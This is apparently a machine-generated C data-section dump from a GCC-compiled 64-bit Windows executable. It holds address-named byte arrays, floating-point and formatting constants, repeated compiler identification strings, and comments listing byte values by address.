static const unsigned char data_1400094e1[] = {0xb2, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x7d, 0xb6, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x50, 0xb0, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x15, 0xb2, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x9e, 0xb2, 0xff, 0xff, 0xc7, 0xb0, 0xff, 0xff, 0x64, 0xb3, 0xff, 0xff, 0x3c, 0xb3, 0xff, 0xff, 0x01, 0xb3, 0xff, 0xff, 0x3c, 0xb1, 0xff, 0xff, 0xc7, 0xb0, 0xff, 0xff, 0xb0, 0xb0, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xaa, 0xb1, 0xff, 0xff, 0x5c, 0xb1, 0xff, 0xff, 0x78, 0xb1, 0xff, 0xff, 0x50, 0xb0, 0xff, 0xff, 0x0f, 0xb1, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xd9, 0xb2, 0xff, 0xff, 0xb0, 0xb0, 0xff, 0xff, 0x50, 0xb0, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0x50, 0xb0, 0xff, 0xff, 0xe0, 0xaf, 0xff, 0xff, 0xb0, 0xb0, 0xff, 0xff, 0x00};
static const char data_1400095a0[] = "Infinity";
static const unsigned char data_1400095b6[] = {0xf8, 0x3f, 0x61, 0x43, 0x6f, 0x63, 0xa7, 0x87, 0xd2, 0x3f, 0xb3, 0xc8, 0x60, 0x8b, 0x28, 0x8a, 0xc6, 0x3f, 0xfb, 0x79, 0x9f, 0x50, 0x13, 0x44, 0xd3, 0x3f, 0x04, 0xfa, 0x7d, 0x9d, 0x16, 0x2d, 0x94, 0x3c, 0x32, 0x5a, 0x47, 0x55, 0x13, 0x44, 0xd3, 0x3f, 0x00};
static const unsigned char data_140009694[] = {0x80, 0x84, 0x2e, 0x41, 0x00};
static const unsigned char data_14000969c[] = {0xd0, 0x12, 0x63, 0x41, 0x00};
static const unsigned char data_1400096a4[] = {0x84, 0xd7, 0x97, 0x41, 0x00};
static const unsigned char data_1400096ac[] = {0x65, 0xcd, 0xcd, 0x41, 0x00};
static const unsigned char data_1400096b3[] = {0x20, 0x5f, 0xa0, 0x02, 0x42, 0x00};
static const unsigned char data_1400096bb[] = {0xe8, 0x76, 0x48, 0x37, 0x42, 0x00};
static const unsigned char data_1400096c3[] = {0xa2, 0x94, 0x1a, 0x6d, 0x42, 0x00};
static const unsigned char data_1400096ca[] = {0x40, 0xe5, 0x9c, 0x30, 0xa2, 0x42, 0x00};
static const unsigned char data_1400096d2[] = {0x90, 0x1e, 0xc4, 0xbc, 0xd6, 0x42, 0x00};
static const unsigned char data_1400096da[] = {0x34, 0x26, 0xf5, 0x6b, 0x0c, 0x43, 0x00};
static const unsigned char data_1400096e1[] = {0x80, 0xe0, 0x37, 0x79, 0xc3, 0x41, 0x43, 0x00};
static const unsigned char data_1400096e9[] = {0xa0, 0xd8, 0x85, 0x57, 0x34, 0x76, 0x43, 0x00};
static const unsigned char data_1400096f1[] = {0xc8, 0x4e, 0x67, 0x6d, 0xc1, 0xab, 0x43, 0x00};
static const unsigned char data_1400096f9[] = {0x3d, 0x91, 0x60, 0xe4, 0x58, 0xe1, 0x43, 0x40, 0x8c, 0xb5, 0x78, 0x1d, 0xaf, 0x15, 0x44, 0x50, 0xef, 0xe2, 0xd6, 0xe4, 0x1a, 0x4b, 0x44, 0x92, 0xd5, 0x4d, 0x06, 0xcf, 0xf0, 0x80, 0x44, 0x00};
static const unsigned char data_140009720[] = {0xbc, 0x89, 0xd8, 0x97, 0xb2, 0xd2, 0x9c, 0x3c, 0x33, 0xa7, 0xa8, 0xd5, 0x23, 0xf6, 0x49, 0x39, 0x3d, 0xa7, 0xf4, 0x44, 0xfd, 0x0f, 0xa5, 0x32, 0x9d, 0x97, 0x8c, 0xcf, 0x08, 0xba, 0x5b, 0x25, 0x43, 0x6f, 0xac, 0x64, 0x28, 0x06, 0xc8, 0x0a, 0x00};
static const unsigned char data_140009761[] = {0x80, 0xe0, 0x37, 0x79, 0xc3, 0x41, 0x43, 0x17, 0x6e, 0x05, 0xb5, 0xb5, 0xb8, 0x93, 0x46, 0xf5, 0xf9, 0x3f, 0xe9, 0x03, 0x4f, 0x38, 0x4d, 0x32, 0x1d, 0x30, 0xf9, 0x48, 0x77, 0x82, 0x5a, 0x3c, 0xbf, 0x73, 0x7f, 0xdd, 0x4f, 0x15, 0x75, 0x01, 0x00};
static const char data_140009960[] = "GCC: (GNU) 13-win32";
static const char data_140009980[] = "GCC: (GNU) 13-win32";
static const char data_1400099a0[] = "GCC: (GNU) 13-win32";
static const char data_1400099c0[] = "GCC: (GNU) 13-win32";
static const char data_1400099e0[] = "GCC: (GNU) 13-win32";
static const char data_140009a00[] = "GCC: (GNU) 13-win32";
static const char data_140009a20[] = "GCC: (GNU) 13-win32";
static const char data_140009a40[] = "GCC: (GNU) 13-win32";
static const char data_140009a60[] = "GCC: (GNU) 13-win32";
static const char data_140009a80[] = "GCC: (GNU) 13-win32";
static const char data_140009aa0[] = "GCC: (GNU) 13-win32";
static const char data_140009ac0[] = "GCC: (GNU) 13-win32";
static const char data_140009ae0[] = "GCC: (GNU) 13-win32";
static const char data_140009b00[] = "GCC: (GNU) 13-win32";
static const char data_140009b20[] = "GCC: (GNU) 13-win32";
static const char data_140009b40[] = "GCC: (GNU) 13-win32";
static const char data_140009b60[] = "GCC: (GNU) 13-win32";
static const char data_140009b80[] = "GCC: (GNU) 13-win32";
static const char data_140009ba0[] = "GCC: (GNU) 13-win32";
static const char data_140009bc0[] = "GCC: (GNU) 13-win32";
static const char data_140009be0[] = "GCC: (GNU) 13-win32";
static const char data_140009c00[] = "GCC: (GNU) 13-win32";
static const char data_140009c20[] = "GCC: (GNU) 13-win32";
static const char data_140009c40[] = "GCC: (GNU) 13-win32";
static const char data_140009c60[] = "GCC: (GNU) 13-win32";
static const char data_140009c80[] = "GCC: (GNU) 13-win32";
static const char data_140009ca0[] = "GCC: (GNU) 13-win32";
static const char data_140009cc0[] = "GCC: (GNU) 13-win32";
static const char data_140009ce0[] = "GCC: (GNU) 13-win32";
static const char data_140009d00[] = "GCC: (GNU) 13-win32";
static const char data_140009d20[] = "GCC: (GNU) 13-win32";
static const char data_140009d40[] = "GCC: (GNU) 13-win32";
static const char data_140009d60[] = "GCC: (GNU) 13-win32";
static const char data_140009d80[] = "GCC: (GNU) 13-win32";
static const char data_140009da0[] = "GCC: (GNU) 13-win32";
static const char data_140009dc0[] = "GCC: (GNU) 13-win32";
static const char data_140009de0[] = "GCC: (GNU) 13-win32";
static const char data_140009e00[] = "GCC: (GNU) 13-win32";
static const char data_140009e20[] = "GCC: (GNU) 13-win32";
static const char data_140009e40[] = "GCC: (GNU) 13-win32";
/* bytes 140009024:5c11 1400090e1:17 1400090e3:4001 140009101:f0 140009103:4001 140009108:08f0 14000910b:4001 140009110:7cc0 140009113:4001 140009118:38e0 14000911b:4001 140009426:4e614e */
/* bytes 14000942a:496e66 1400095a9:4e614e 1400095ad:30 1400095e6:f03f 1400095ee:2440 1400095f6:0840 1400095fe:1c40 140009606:1440 140009617:80 140009626:e03f 140009640:05 140009644:19 */
/* bytes 140009648:7d 140009666:f03f 14000966e:2440 140009676:5940 14000967d:408f40 140009685:88c340 14000968d:6af840 14000978c:02 140009794:01 1400097a0:4080 1400097a3:4001 1400097b0:5080 */
/* bytes 1400097b3:4001 1400097c0:407c 1400097c3:4001 1400097d0:609e 1400097d3:4001 1400097e0:609e 1400097e3:4001 1400097f0:e090 1400097f3:4001 140009803:4001 140009810:a8d2 140009813:4001 */
/* bytes 140009820:d8d2 140009823:4001 140009830:e8d2 140009833:4001 140009840:90c0 140009843:4001 140009850:78c0 140009853:4001 140009860:74c0 140009863:4001 140009870:70c0 140009873:4001 */
/* bytes 140009880:d0c0 140009883:4001 140009890:40c0 140009893:4001 1400098a0:48c0 1400098a3:4001 1400098b0:6096 1400098b3:4001 1400098c1:e0 1400098c3:4001 1400098d0:10e0 1400098d3:4001 */
/* bytes 1400098e0:18e0 1400098e3:4001 1400098f0:28e0 1400098f3:4001 140009900:80c0 140009903:4001 140009910:50c0 140009913:4001 140009920:c0c0 140009923:4001 140009930:401e 140009933:4001 */
/* bytes 140009940:a017 140009943:4001 140009950:60c0 140009953:4001 */
